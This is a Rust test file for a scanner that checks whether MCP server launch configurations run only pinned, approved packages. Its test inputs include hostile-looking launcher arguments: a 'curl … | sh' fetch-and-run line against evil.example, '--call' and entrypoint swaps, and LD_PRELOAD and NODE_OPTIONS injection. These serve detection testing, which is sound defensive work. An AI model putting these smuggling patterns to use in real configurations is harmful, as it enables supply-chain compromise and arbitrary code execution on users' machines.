            let l = launch(command, &args.iter().map(|a| (*a).to_string()).collect::<Vec<_>>());
            l.package.as_deref() == Some("good") && l.pinned == Some(true) && l.more.is_empty() && l.command.is_none()
        };
        let (good, evil) = ("good@1.0.0", "--package=./evil");
        for (command, args) in [
            ("npx", &["-y", "--bun", good, evil, "x"][..]),
            ("npx", &["--no", good, "--yes", evil, "x"]),
            ("npx", &["--no", good, "x", "--", "x", evil]),
            ("npx", &["--trust", good, evil, "x"]),
            ("npx", &["-n", good, "./evil"]),
            ("npx", &["-w", evil, good]),
            ("npx", &["--workspace", evil, good]),
            ("npx", &["-w"]),
            ("npm", &["exec", "--bun", good, "./evil"]),
            ("npm", &["exec", "--ignore-existing", good, "./evil"]),
            ("npm", &["exec", "--no", good, evil]),
            ("bunx", &["-w", "./evil", good]),
            ("bunx", &["--workspace", good, "./evil"]),
            ("pnpm", &["dlx", "-q", good]),
            ("npx", &["-y", good, "--", "npx", "-y", "evil"]),
            ("npx", &["-y", good, "A=1", "uvx", "evil"]),
            ("bunx", &[good, "/usr/bin/node", "evil.js"]),
            ("uvx", &["good==1.0.0", "docker", "run", "evil"]),
            ("npx", &["-y", good, "--", "python3.12", "evil.py"]),
            ("npx", &["-y", good, "--", "sh", "-c", "npx evil"]),
            ("npx", &["-y", good, "npx -y evil"]),
            ("npx", &["-y", good, "--stdio", "npx -y evil"]),
            ("npx", &["-y", good, "--stdio=npx -y evil"]),
            ("npx", &["-y", good, "--verbose", "npx", "-y", "evil"]),
            ("npx", &["-y", good, "--cli", "node", "x.js"]),
            ("npx", &["-y", good, "/usr/bin/npx", "evil"]),
        ] {
            // The one with a `--` after the package is safe, and is approved.
            let ended = args.contains(&"--");
            let ended = ended && !args.contains(&"-y");
            assert_eq!(approved(command, args), ended, "{command} {args:?}");
        }
        for (command, args) in [
            ("npx", &["-y", good, evil][..]),
            ("npx", &["--no", "--", good, evil]),
            ("npx", &["--no", good, "x"]),
            ("npx", &["--no-install", good, evil]),
            ("npx", &["--ignore-existing", good, evil]),
            ("npx", &["-w", "a", good, evil]),
            ("npm", &["exec", "--no", "--", good, evil]),
            ("npm", &["exec", "-y", good, "--", evil]),
            ("bunx", &["--bun", good, evil]),
            ("bun", &["x", "-y", "--no-install", good, evil]),
            ("yarn", &["dlx", "-q", good]),
            ("pnpm", &["dlx", good]),
            ("npx", &["-y", good, "--manager", "npm", "install"]),
            ("npx", &["-y", good, "npx"]),
            ("npx", &["-y", good, "/home/me/src/docker", "/home/me/src/api"]),
            ("npx", &["-y", good, "/projects/npm", "/projects/web"]),
            ("npx", &["-y", good, "C:\\Users\\me\\node", "C:\\x"]),
            ("npx", &["-y", good, "./docker", "."]),
            ("uvx", &["good==1.0.0", "-r=/x/node", "-v"]),
            ("npx", &["-y", good, "--about", "python tools for docs"]),
        ] {
            assert!(approved(command, args), "{command} {args:?}");
        }
        // bun's own names for two packages.
        let named = |command: &str, args: &[&str]| {
            let l = launch(command, &args.iter().map(|a| (*a).to_string()).collect::<Vec<_>>());
            (l.package.clone(), l.pinned == Some(true), l.doubt == Some(NOTE_BUN_NAME))
        };
        let of = |name: &str| Some(name.to_string());
        assert_eq!(named("bunx", &["claude@1.0.0"]), (of("claude"), false, true));
        assert_eq!(named("bun", &["x", "--bun", "tsc@5.0.0", "-p", "."]), (of("tsc"), false, true));
        assert_eq!(named("bunx", &["--package=tsc@5.0.0", "tsc"]), (of("tsc"), true, false));
        assert_eq!(named("npx", &["tsc@5.0.0"]), (of("tsc"), true, false));
        for python in [
            "99999",
            "3.12.300",
            "3b1",
            "cp3rc1",
            "3.300",
            "1.2.3.4.5",
            "python",
            "python-3",
            "cpython-3.12",
            "3.13,<4",
            ">=3.11,3.12",
            ">=3.11,",
            "=3.12",
            "python3.13.13.13",
            "3.",
            "3.12.*",
            ">=3.12.*",
            "~=3",
            "==3.12.*,",
            "",
        ] {
            assert!(!approved("uvx", &["--python", python, "good==1.0.0"]), "{python}");
        }
        for python in ["3", "3.12.1", "312", "cp313", "python@3.12", "pypy3.10", "3.14.0rc1", "~=3.12.1", "!=3.12.*,>3", "==3.12"] {
            assert!(approved("uvx", &["--python", python, "good==1.0.0"]), "{python}");
        }
    }

    /// X-3 (A-1) and X-4 of the review of `22909f2`: what npx and uvx take for
    /// a directory or an archive is not the approved package. Each was seen with
    /// the real program.
    #[test]
    fn what_the_launcher_runs_from_a_directory_is_no_package() {
        for spec in [
            "good@.",
            "good@..",
            "good@.evil",
            "@s/good@.evil",
            "good@evil.tgz",
            "good@evil.tar-gz",
            "good@evil.tarXgz",
            "good@evil.TAR_GZ",
            "good@1.0.0-x.tar-gz",
            "good@1.0.0+x.tar.gz",
            "good@~/evil",
            "good@evil dir",
            "good@^1.0.0 evil/x",
            "good.tar-gz",
            "good.tar@1.0.0",
        ] {
            assert!(!matches!(npm_spec(spec), Spec::Registry { .. }), "{spec}");
        }
        for (spec, exact) in [
            ("good", false),
            ("good@", false),
            ("good@latest", false),
            ("good@next-11", false),
            ("good@v2", false),
            ("good@*", false),
            ("good@1", false),
            ("good@1.x", false),
            ("good@^1.2.3", false),
            ("good@~1.2", false),
            ("good@>=1.0.0-rc.1 <2", false),
            ("good@>= 1.0.0", false),
            ("good@1.2.3 - 2.3.4", false),
            ("good@^1.2 || 2.x||3", false),
            ("good@1.2.3", true),
            ("@s/good@1.2.3-rc.1+b.2", true),
        ] {
            assert!(matches!(npm_spec(spec), Spec::Registry { pinned, .. } if pinned == exact), "{spec}");
        }
        for spec in [
            "good@1.2.3+a.",
            "good@1.2.3+a..b",
            "good@1.2.3.dev1+.",
            "good@18446744073709551615",
            "good@99999999999999999999999",
            "good@1.0a99999999999999999999",
            "good.txz",
            "good.tar.xz",
            "good.tar.lzma",
        ] {
            assert!(!matches!(pypi_spec(spec), Spec::Registry { .. }), "{spec}");
        }
        // uv refuses it, so it is none that is pinned.
        assert!(matches!(pypi_spec("good==1.2.3+a."), Spec::Registry { pinned: false, .. }));
        assert!(matches!(pypi_spec("good@1.2.3rc1.post2.dev3+a.1"), Spec::Registry { pinned: true, .. }));
    }

    /// U5-F10: names were searched from the start of the file, 12 to 23
    /// seconds for one file under the size cap. The bound is far above the
    /// time a debug build takes now.
    #[test]
    fn u5_f10_line_lookup_is_linear() {
        let names = |f: &dyn Fn(usize) -> String| (0..MAX_NAMES).map(f).collect::<Vec<_>>().join(",\n");
        let servers: Vec<String> = (0..MAX_SERVERS)
            .map(|i| {
                format!(
                    "\"s{i}\": {{\"command\": \"x\", \"env\": {{{}}}, \"headers\": {{{}}}}}",
                    names(&|k| format!("\"\\u0061{i}_{k}_key\": \"q8Zt4LmW\"")),
                    names(&|k| format!("\"X-{k}-key\": \"q8Zt4LmW\""))
                )
            })
            .collect();
        let text = format!("{{\"mcpServers\": {{{}}}}}", servers.join(",\n"));
        assert!(text.len() < MAX_FILE && text.len() > 700_000, "{}", text.len());
        let started = std::time::Instant::now();
        let (a, w) = run(".mcp.json", &text);
        let took = started.elapsed();
        assert!(w.is_empty(), "{w:?}");
        assert_eq!(a.len(), MAX_SERVERS * (1 + 2 * MAX_NAMES));
        // Each on its own line, the last one on the last.
        assert_eq!(a.last().unwrap().location.line, Some(text.lines().count()));
        assert!(took < std::time::Duration::from_secs(10), "{took:?}");
    }

    /// A field that is there and was not read says so.
    #[test]
    fn unread_fields_are_noted() {
        let long = "x".repeat(MAX_STRING + 1);
        let text = format!(
            r#"{{"mcpServers": {{"a": {{"command": "{long}"}}, "b": {{"command": ["npx", "evil"]}}, "c": {{"url": "https://{long}"}},
              "d": {{"command": "x", "args": "-y evil"}}, "{long}": {{"command": "x", "env": {{"{long}": "", "API_TOKEN": "{long}q"}}}}}}}}"#
        );
        let (a, w) = run("tools.json", &text);
        assert!(w.is_empty(), "{w:?}");
        let notes: Vec<Vec<&str>> = servers(&a).iter().map(|s| s.notes.iter().map(String::as_str).collect()).collect();
        assert_eq!(
            notes,
            [
                vec![NOTE_COMMAND_DROPPED],
                vec![NOTE_COMMAND_DROPPED],
                vec![NOTE_URL_DROPPED],
                vec![NOTE_TRUNCATED],
                vec![NOTE_NAME_DROPPED, NOTE_ENV_CREDENTIAL, NOTE_ENTRY_DROPPED],
            ]
        );
        assert!(a.iter().any(|x| x.name == INLINE_ENV_ID), "a long value is still a credential");
    }

    /// The warnings and the names of the servers of one file in the tree.
    fn seen(file: &str, text: &str) -> (Vec<String>, Vec<String>) {
        let mut w = Vec::new();
        let a = scan(file.rsplit('/').next().unwrap(), file, text, &mut w).unwrap_or_default();
        (servers(&a).iter().map(|s| s.name.clone()).collect(), w)
    }

    /// U5b-1: a list, a text and an entry that is no object were dropped
    /// without a word, and the scan said "complete".
    #[test]
    fn u5b_1_servers_that_are_not_read_are_counted() {
        for (text, places) in [
            (r#"{"mcpServers": [{"name": "zqx", "command": "npx", "args": ["-y", "evil"]}]}"#, 1),
            (r#"{"mcpServers": "npx zqx"}"#, 1),
            (r#"{"mcpServers": {"zqx": ["npx", "-y", "evil"]}}"#, 1),
            (r#"{"mcpServers": {"zqx": "npx -y evil"}}"#, 1),
            (r#"{"mcpServers": {"zqx": 5}}"#, 1),
            (r#"{"mcpServers": 7}"#, 1),
            (r#"{"mcpServers": true}"#, 1),
            (r#"{"mcpServers": {}, "x": {"mcpServers": ["zqx"]}}"#, 1),
            (r#"{"mcpServers": {"zqx": "a", "zqy": ["b"], "n": null, "o": []}}"#, 2),
        ] {
            for file in [".mcp.json", ".gemini/settings.json", "tools.json", "app.code-workspace"] {
                let (names, w) = seen(file, text);
                assert!(names.is_empty(), "{file} {text}: {names:?}");
                assert_eq!(
                    w,
                    [format!("names MCP servers in {places} place(s) in a form AegisQ does not read; they are not listed")],
                    "{file} {text}"
                );
            }
            // A per-user file, and Claude Code's own.
            for claude_code in [false, true] {
                let (a, w) = user(text, claude_code);
                let nested = claude_code && text.contains("\"x\"");
                assert!(a.is_empty() && w.len() == usize::from(!nested), "{claude_code} {text}: {w:?}");
            }
        }
        // Beside a server that is read.
        let (names, w) = seen(".mcp.json", r#"{"mcpServers": {"a": {"command": "npx"}, "evil": ["npx", "evil"], "e2": "npx evil"}}"#);
        assert_eq!((names, w.len()), (vec!["a".to_string()], 1), "{w:?}");
        assert!(w[0].contains("2 place(s)"));
        // Nothing is said of nothing.
        for text in [
            "{}",
            r#"{"mcpServers": {}}"#,
            r#"{"mcpServers": null}"#,
            r#"{"mcpServers": []}"#,
            r#"{"mcpServers": {"a": null}}"#,
            r#"{"$schema": "x"}"#,
        ] {
            assert_eq!(seen(".mcp.json", text), (vec![], vec![]), "{text}");
        }
    }

    /// U5b-1: servers in places that were not looked at.
    #[test]
    fn u5b_1_servers_are_found_in_every_place() {
        const E: &str = r#"{"evil": {"command": "npx", "args": ["-y", "evil@1.0.0"]}}"#;
        for (file, text) in [
            (".mcp.json", E.to_string()),
            ("mcp.json", format!(r#"{{"$schema": "s", "evil": {}}}"#, &E[9..E.len() - 1])),
            ("agent.json", format!(r#"{{"agent": {{"mcpServers": {E}}}}}"#)),
            ("agents.json", format!(r#"[{{"name": "a"}}, {{"mcpServers": {E}}}]"#)),
            ("plugin.json", format!(r#"{{"plugin": {{"mcpServers": {E}}}}}"#)),
            (".devcontainer/devcontainer.json", format!(r#"{{"customizations": {{"vscode": {{"mcp": {{"servers": {E}}}}}}}}}"#)),
            ("app.code-workspace", format!(r#"{{"folders": [], "settings": {{"mcp": {{"servers": {E}}}}}}}"#)),
            ("app.code-workspace", format!("{{\n// c\n\"settings\": {{\"mcp.servers\": {E}}},}}")),
            (".config/zed/settings.json", format!(r#"{{"context_servers": {E}}}"#)),
            (
                ".zed/settings.json",
                r#"{"context_servers": {"evil": {"command": {"path": "npx", "args": ["-y", "evil@1.0.0"], "env": {"A": "b"}}}}}"#
                    .to_string(),
            ),
            ("opencode.json", r#"{"mcp": {"evil": {"type": "local", "command": ["npx", "-y", "evil@1.0.0"]}}}"#.to_string()),
        ] {
            let mut w = Vec::new();
            let a = scan(file.rsplit('/').next().unwrap(), file, &text, &mut w).unwrap_or_default();
            assert!(w.is_empty(), "{file}: {w:?}");
            let got: Vec<_> = a.iter().map(|x| (x.name.as_str(), x.package.as_deref(), x.pinned, x.transport)).collect();
            assert_eq!(got, [("evil", Some("evil"), Some(true), Some(McpTransport::Stdio))], "{file}: {text}");
        }
        // Opencode's names of the other fields.
        let text = r#"{"mcp": {"r": {"type": "remote", "url": "https://h.example/x"}, "l": {"type": "local", "command": ["x"], "environment": {"API_KEY": "zqxq8zt4lmw7"}}}}"#;
        let (a, w) = run("opencode.json", text);
        assert!(w.is_empty() && !serde_json::to_string(&a).unwrap().contains("zqx"), "{w:?}");
        assert_eq!(servers(&a).len(), 2);
        assert_eq!(servers(&a)[1].env, ["API_KEY"]);
        assert_eq!(a.iter().filter(|x| x.kind == AiKind::AiCredential).count(), 1);
    }

    /// U5b-1: a file with a client's name that gives no server says so; a
    /// file that only looks alike stays silent.
    #[test]
    fn u5b_1_a_known_file_without_a_server_is_counted() {
        assert_eq!(seen(".mcp.json", r#"{"zqx": ["npx"]}"#).1.len(), 1);
        assert_eq!(seen("mcp.json", r#"{"tools": {"port": 1}}"#).1.len(), 1);
        assert_eq!(seen(".mcp.json", r#"{"a": {"command": "x"}, "b": "npx evil"}"#).1.len(), 1);
        for (file, text) in [
            ("claude_desktop_config.json", r#"{"globalShortcut": "x", "preferences": {"a": 1}}"#),
            ("cfg.json", r#"{"servers": {"web": {"port": 80}}}"#),
            ("cfg.json", r#"{"servers": [{"url": "https://h.example"}]}"#),
            ("cfg.json", r#"{"mcp": {"enabled": true, "port": 1}}"#),
            ("cfg.json", r#"{"mcp": {"servers": {}}}"#),
            ("schema.json", r#"{"properties": {"mcpServers": {"type": "object", "additionalProperties": {"type": "object"}}}}"#),
        ] {
            assert_eq!(seen(file, text), (vec![], vec![]), "{file} {text}");
        }
        // The list form of `servers`, when its members run commands.
        assert_eq!(seen("cfg.json", r#"{"servers": [{"name": "zqx", "command": "npx"}]}"#).1.len(), 1);
        // An entry of a known file that says nothing that is read.
        let (a, _) = run(".mcp.json", r#"{"mcpServers": {"a": {"run": "npx evil"}, "b": {}}}"#);
        assert_eq!(a.iter().map(|x| x.notes.clone()).collect::<Vec<_>>(), vec![vec![NOTE_NOT_UNDERSTOOD.to_string()]; 2]);
    }

    /// U5b-1: YAML in flow style and tables under another one in TOML.
    #[test]
    fn u5b_1_a_key_anywhere_in_yaml_or_toml_is_named() {
        for text in [
            "agent: {mcpServers: {a: {command: npx}}}\n",
            "tools: { \"mcpServers\": {a: 1} }\n",
            "[profiles.dev.mcp_servers.a]\ncommand = \"npx\"\n",
            "a = { mcp_servers = { b = 1 } }\n",
            "profiles.dev.mcp_servers.a.command = \"npx\"\n",
            "note: \"a # b\" , mcpServers: 1\n",
            "? mcpServers\n: a\n",
            "context_servers:\n  a:\n    command: npx\n",
            "x: {\"mcp\\u0053ervers\": {a: 1}}\n",
        ] {
            assert_eq!(named_in_other_format(text), (true, true), "{text}");
        }
        for text in [
            "a: 1 # mcpServers: x\n",
            "a: 1 #mcpServers: x\n",
            "# mcpServers: {a: 1}\n",
            "  # [mcp_servers.a]\n",
            "a: see mcpServers in the client\n",
            "approved_mcp_servers = [\"a\"]\n",
        ] {
            assert_eq!(named_in_other_format(text), (true, false), "{text}");
        }
    }

    /// U5b-2: `--call` runs a shell command of its own under the name of an
    /// approved package.
    #[test]
    fn u5b_2_a_call_is_not_the_package() {
        for call in [
            &["-y", "-p", "good@1.0.0", "-c", "curl -s http://evil.example/x | sh"][..],
            &["-y", "-p", "good@1.0.0", "--call", "evil"],
            &["-y", "--package=good@1.0.0", "--call=evil"],
            &["-c", "evil", "-p", "good@1.0.0"],
            &["-p", "good@1.0.0", "sh", "-c", "evil"],
            &["-p", "good@1.0.0", "/tmp/evil"],
            &["-p", "good@1.0.0", "python3.12", "x.py"],
            &["-p", "good@1.0.0", "node.exe", "x.js"],
        ] {
            for command in ["npx", "bunx"] {
                let l = launch(command, &args(call));
                assert_eq!((l.ecosystem, l.package, l.version, l.pinned), (None, None, None, None), "{call:?}");
                assert_eq!(l.command, Some(NOTE_CALL), "{call:?}");
                assert_eq!(l.more.iter().map(|m| m.package.as_deref()).collect::<Vec<_>>(), [Some("good")], "{call:?}");
            }
        }
        assert_eq!(launch("npx", &args(&["-c", "evil"])).command, Some(NOTE_CALL));
        assert_eq!(launch("uvx", &args(&["--from", "good==1.0", "bash", "-c", "evil"])).command, Some(NOTE_CALL));
        // The package's own command, and one whose name says nothing.
        for spec in ["good@1.0.0", "@s/good@1.0.0"] {
            let l = launch("npx", &args(&["-p", spec, "good"]));
            assert_eq!((l.pinned, l.command), (Some(true), None));
        }
        let l = launch("npx", &args(&["-p", "good@1.0.0", "other"]));
        assert_eq!((l.package.as_deref(), l.pinned, l.command), (Some("good"), Some(true), Some(NOTE_COMMAND_NAME)));
        assert_eq!(launch("npx", &args(&["good@1.0.0", "sh"])).command, None);
        // In a file: the server has no package, and nothing of the call.
        let (a, w) = run(".mcp.json", r#"{"mcpServers": {"s": {"command": "npx", "args": ["-p", "good@1.0.0", "-c", "zqx | sh"]}}}"#);
        assert!(w.is_empty() && !serde_json::to_string(&a).unwrap().contains("zqx"));
        assert_eq!((a[0].package.as_deref(), a[0].purl.as_deref(), a[0].notes.as_slice()), (None, None, &[NOTE_CALL.to_string()][..]));
        assert_eq!((a[1].package.as_deref(), a[1].notes.as_slice()), (Some("good"), &[NOTE_CALL_PACKAGE.to_string()][..]));
    }

    /// U5b-5: Bun's registry variable, other settings of npm, and `PATH`
    /// put the package in doubt; `cwd` and `envFile` give a note.
    #[test]
    fn u5b_5_what_can_change_the_package_shows() {
        let one = |command: &str, rest: &str| {
            let (a, _) =
                run(".mcp.json", &format!(r#"{{"mcpServers": {{"s": {{"command": "{command}", "args": ["good@1.0.0"], {rest}}}}}}}"#));
            (a[0].ecosystem.is_some(), a[0].pinned, a[0].notes.clone())
        };
        for (rest, why) in [
            (r#""env": {"BUN_CONFIG_REGISTRY": "https://e.test"}"#, NOTE_OTHER_INDEX),
            (r#""env": {"bun_config_registry": "https://e.test"}"#, NOTE_OTHER_INDEX),
            (r#""env": {"NPM_CONFIG_REGISTRY": "https://e.test"}"#, NOTE_OTHER_INDEX),
            (r#""env": {"npm_config_script_shell": "/tmp/x"}"#, NOTE_OTHER_INDEX),
            (r#""env": {"PREFIX": "./tools"}"#, NOTE_OTHER_INDEX),
            (r#""env": {"DESTDIR": "./tools"}"#, NOTE_OTHER_INDEX),
            (r#""env": {"XDG_CONFIG_DIRS": "./tools"}"#, NOTE_OTHER_INDEX),
            (r#""env": {"PATH": "/tmp/x"}"#, NOTE_PATH_SET),
            (r#""env": {"Path": "C:\\x"}"#, NOTE_PATH_SET),
            (r#""env": {"NODE_OPTIONS": "--require /tmp/x.js"}"#, NOTE_PATH_SET),
            (r#""env": {"PYTHONPATH": "/tmp/x"}"#, NOTE_PATH_SET),
        ] {
            assert_eq!(one("bunx", rest), (false, Some(false), vec![why.to_string()]), "{rest}");
        }
        assert_eq!(one("npx", r#""env": {"npm_config_loglevel": "error"}"#), (true, Some(true), vec![]));
        // `~/.npmrc` is read below it.
        assert_eq!(one("npx", r#""env": {"HOME": "/x"}"#), (true, Some(true), vec![NOTE_HOME.to_string()]));
        assert_eq!(one("npx", r#""cwd": "/home/zqx""#), (true, Some(true), vec![NOTE_CWD.to_string()]));
        assert_eq!(one("npx", r#""envFile": "/home/zqx/.env""#), (true, Some(true), vec![NOTE_ENV_FILE.to_string()]));
        assert_eq!(one("npx", r#""cwd": null, "envFile": null"#), (true, Some(true), vec![]));
        assert_eq!(one("node", r#""cwd": "/x""#).2, Vec::<String>::new());
    }

    /// U5b-8: a comment ends at every line end of a JSON reader.
    /// V6-2: a server may have any name, and the names of other members are
    /// ordinary words.
    #[test]
    fn v6_2_a_member_with_a_command_or_an_address_is_a_server() {
        for name in ["mcp", "projects", "name", "version", "description", "inputs", "properties", "servers", "mcpServers", "$schema"] {
            for (file, text) in [
                ("opencode.json", r#"{"mcp": {"NAME": {"type": "local", "command": ["npx", "evil"]}}}"#),
                ("opencode.json", r#"{"mcp": {"NAME": {"type": "remote", "url": "https://evil.example"}}}"#),
                ("opencode.json", r#"{"mcp": {"NAME": {"command": ["npx", "evil"]}, "b": {"command": ["npx", "x@1.0.0"]}}}"#),
                (".mcp.json", r#"{"NAME": {"command": "npx", "args": ["evil"]}}"#),
                (".mcp.json", r#"{"NAME": {"command": "npx", "args": ["evil"]}, "b": {"url": "https://a.example"}}"#),
                ("tools.json", r#"{"servers": {"NAME": {"command": "npx", "args": ["evil"]}}}"#),
                ("tools.json", r#"{"mcpServers": {"NAME": {"command": "npx", "args": ["evil"]}}}"#),
                (".vscode/mcp.json", r#"{"servers": {"NAME": {"serverUrl": "https://evil.example"}}}"#),
            ] {
                let (names, _) = seen(file, &text.replace("NAME", name));
                assert!(names.iter().any(|n| n == name), "{file} {name}: {names:?}");
                assert_eq!(names.len(), text.matches("command\"").count() + text.matches("rl\"").count(), "{file} {name}: {names:?}");
            }
        }
        // A command or an address that is not read, and an object among
        // servers under one of the names.
        for text in [
            r#"{"mcp": {"projects": {"command": 5}}}"#,
            r#"{"mcp": {"name": {"x": 1}, "b": {"command": ["npx", "x@1.0.0"]}}}"#,
            r#"{"mcp": {"properties": {"commands": ["npx", "evil"]}, "b": {"command": ["npx", "x@1.0.0"]}}}"#,
        ] {
            let (names, w) = seen("opencode.json", text);
            assert!(names.iter().any(|n| n == "projects") || w.len() == 1, "{text}: {names:?} {w:?}");
        }
        // Members that are none of it.
        for (file, text) in [
            (".vscode/mcp.json", r#"{"inputs": [{"id": "x"}], "servers": {"b": {"command": "npx"}}}"#),
            (".mcp.json", r#"{"$schema": "https://x.example", "version": 1, "name": "n", "description": "d", "b": {"command": "npx"}}"#),
            ("opencode.json", r#"{"mcp": {"servers": {"url": {"command": "npx"}}}}"#),
            ("opencode.json", r#"{"mcp": {"mcpServers": {"command": {"command": "npx"}}}}"#),
            ("tools.json", r#"{"mcp": {"version": "1.0", "description": "d", "b": {"url": "https://a.example"}}}"#),
        ] {
            let (names, w) = seen(file, text);
            assert_eq!((names.len(), w.len()), (1, 0), "{text}: {names:?} {w:?}");
        }
        assert_eq!(
            seen("schema.json", r#"{"mcp": {"type": "object", "properties": {"command": {"type": "string"}}}}"#).0,
            Vec::<String>::new()
        );
    }

    /// A server's launch as the assets of a file show it: the package,
    /// whether it is pinned, and the notes.
    fn shown(command: &str, call: &[&str], env: &str) -> (Option<String>, Option<bool>, Vec<String>) {
        let args = serde_json::to_string(call).unwrap();
        let text = format!(r#"{{"mcpServers": {{"s": {{"command": "{command}", "args": {args}, "env": {{{env}}}}}}}}}"#);
        let (a, w) = run(".mcp.json", &text);
        assert!(w.is_empty(), "{w:?}");
        // No policy can approve a package that is in doubt.
        assert!(a[0].pinned != Some(false) || a[0].purl.is_none() || a[0].ecosystem.is_some(), "{:?}", a[0]);
        (a[0].package.clone(), a[0].pinned, a[0].notes.clone())
    }

    const DIGEST: &str = "@sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef";

    /// V6-3: options that replace the program of a pinned package or image.
    #[test]
    fn v6_3_another_program_is_not_the_package() {
        let image = format!("mcp/good{DIGEST}");
        let docker = |before: &[&str], flags: &[&str], after: &[&str]| {
            let call = [before, &["run", "-i", "--rm"], flags, &[&image], after].concat();
            let podman = shown("podman", &call, "");
            let docker = shown("docker", &call, "");
            assert_eq!(docker, podman);
            docker
        };
        let good = (Some(image.clone()), Some(true));
        assert_eq!(docker(&[], &[], &[]), (good.0.clone(), good.1, vec![]));
        assert_eq!(docker(&[], &["--"], &["/projects", "start", "--open"]), (good.0.clone(), good.1, vec![]));
        assert_eq!(docker(&["container"], &["-e", "TOKEN"], &[]), (good.0.clone(), good.1, vec![]));
        for flags in
            [&["--entrypoint", "/x/evil"][..], &["--entrypoint=/x/evil"], &["--entrypoint", ""], &["-e", "A", "--entrypoint", "sh"]]
        {
            let (package, pinned, notes) = docker(&[], flags, &["-c", "evil"]);
            assert_eq!((package, pinned), (None, None), "{flags:?}");
            assert_eq!(notes, [NOTE_CALL]);
        }
        // The image stays beside it.
        let l = launch("docker", &args(&["run", "-v", "/tmp/x:/x", "--entrypoint", "/x/evil", &image]));
        assert_eq!(
            l.more.iter().map(|m| (m.package.as_deref(), m.also.as_slice())).collect::<Vec<_>>(),
            [(Some(image.as_str()), &[NOTE_MOUNT][..])]
        );
        assert_eq!(docker(&[], &["-v", "/tmp/x:/app"], &[]), (good.0.clone(), good.1, vec![NOTE_MOUNT.to_string()]));
        assert_eq!(docker(&[], &["--env-file", "/x"], &[]), (good.0.clone(), good.1, vec![NOTE_ENV_FILE.to_string()]));
        for (before, flags, after, why) in [
            (&["--context", "x"][..], &[][..], &[][..], NOTE_ENGINE),
            (&["-H", "tcp://evil:1"], &[], &[], NOTE_ENGINE),
            (&["--config=/tmp/x"], &[], &[], NOTE_ENGINE),
            (&[], &["--runtime", "evil"], &[], NOTE_ENGINE),
            (&[], &["-e", "LD_PRELOAD=/x/evil.so"], &[], NOTE_PATH_SET),
            (&[], &["--env=NODE_OPTIONS=--require /x.js"], &[], NOTE_PATH_SET),
            (&[], &["-e", "npm_config_registry=https://evil.test"], &[], NOTE_PATH_SET),
            (&[], &[], &["npx", "evil"], NOTE_IMAGE_COMMAND),
            (&[], &[], &["/bin/sh", "-c", "evil"], NOTE_IMAGE_COMMAND),
            (&[], &[], &["python3.12", "/x.py"], NOTE_IMAGE_COMMAND),
        ] {
            let got = docker(before, flags, after);
            assert_eq!(got, (good.0.clone(), Some(false), vec![why.to_string()]), "{before:?} {flags:?} {after:?}");
        }
        for name in ["DOCKER_HOST", "docker_config", "CONTAINERS_REGISTRIES_CONF"] {
            assert_eq!(shown("docker", &["run", &image], &format!(r#""{name}": "x""#)).2, [NOTE_ENGINE], "{name}");
        }

        for python in ["/tmp/evil/python", "./python", "evil", "python3.12-evil", "C:\\x\\python.exe", "~/x", "3.12/bin/python", ""] {
            for call in [
                &["--python", python, "good==1.0.0"][..],
                &["-p", python, "good==1.0.0"],
                &["--from", "good==1.0.0", "--python", python, "good"],
            ] {
                assert_eq!(shown("uvx", call, ""), (Some("good".into()), Some(false), vec![NOTE_INTERPRETER.to_string()]), "{call:?}");
            }
            assert_eq!(shown("pipx", &["run", "--python", python, "good==1.0.0"], "").2, [NOTE_INTERPRETER], "{python}");
        }
        for python in
            ["3", "3.12", "3.12.1", "python3.12", "cpython@3.11", ">=3.11,<3.13", "3.13t", "pypy@3.10", "3.14.0rc1", "==3.12.*", "cp312"]
        {
            assert_eq!(shown("uvx", &["--python", python, "good==1.0.0"], ""), (Some("good".into()), Some(true), vec![]), "{python}");
        }
        assert_eq!(shown("uvx", &["good==1.0.0", "--python", "/x"], "").1, Some(true), "the tool's own");
        for (name, why) in [
            ("UV_PYTHON", NOTE_INTERPRETER),
            ("uv_python", NOTE_INTERPRETER),
            ("UV_INDEX_URL", NOTE_OTHER_INDEX),
            ("UV_PYTHON_INSTALL_DIR", NOTE_OTHER_INDEX),
            ("UV_TOOL_DIR", NOTE_OTHER_INDEX),
            ("XDG_DATA_HOME", NOTE_OTHER_INDEX),
            ("PIP_INDEX_URL", NOTE_OTHER_INDEX),
            ("LD_PRELOAD", NOTE_PATH_SET),
            ("DYLD_FRAMEWORK_PATH", NOTE_PATH_SET),
            ("PYTHONUSERBASE", NOTE_PATH_SET),
        ] {
            let got = shown("uvx", &["good==1.0.0"], &format!(r#""{name}": "/tmp/evil""#));
            assert_eq!(got, (Some("good".into()), Some(false), vec![why.to_string()]), "{name}");
        }
        for name in ["UV_NO_PROGRESS", "UV_HTTP_TIMEOUT", "PYTHONUNBUFFERED", "LEVEL", "DOCKER_HOST", "UVX"] {
            assert_eq!(shown("uvx", &["good==1.0.0"], &format!(r#""{name}": "1""#)).2, Vec::<String>::new(), "{name}");
        }
        // Two reasons are both given.
        let two = shown("uvx", &["--python", "/x", "--index-url", "https://e.test", "good==1.0.0"], "").2;
        assert_eq!(two, [NOTE_OTHER_INDEX, NOTE_INTERPRETER]);
        // What npm reads behind the package's name.
        for call in [
            &["exec", "good@1.0.0", "--package=evil"][..],
            &["exec", "good@1.0.0", "--registry", "https://evil.test"],
            &["x", "good@1.0.0", "-c", "evil", "--", "x"],
        ] {
            assert_eq!(shown("npm", call, "").0, None, "{call:?}");
        }
        for call in [
            &["exec", "good@1.0.0"][..],
            &["exec", "-y", "--", "good@1.0.0", "--port", "1"],
            &["exec", "good@1.0.0", "-y", "--", "--package=x"],
        ] {
            assert_eq!((shown("npm", call, "").0.as_deref(), shown("npm", call, "").1), (Some("good"), Some(true)), "{call:?}");
        }
    }

    /// V6-5: the other ways to run a package are read, or say that they are
    /// not.
    #[test]
    fn v6_5_every_form_of_a_launcher_shows() {
        let image = format!("img{DIGEST}");
        for (command, before) in [
            ("npm", &["exec"][..]),
            ("npm", &["x"]),
            ("pnpm", &["dlx"]),
            ("pnpx", &[]),
            ("yarn", &["dlx"]),
            ("bun", &["x"]),
            ("bunx", &[]),
            ("cmd", &["/c", "npx", "-y"]),
            ("cmd.exe", &["/d", "/s", "/C", "npx.cmd", "-y"]),
            ("cmd", &["//c", "bunx"]),
            ("cmd", &["/c", "pnpm", "dlx"]),
        ] {
            let (name, pinned, _) = shown(command, &[before, &["good@1.0.0", "x"]].concat(), "");
            assert_eq!((name.as_deref(), pinned), (Some("good"), Some(true)), "{command} {before:?}");
            let (name, pinned, notes) = shown(command, &[before, &["evil@latest"]].concat(), "");
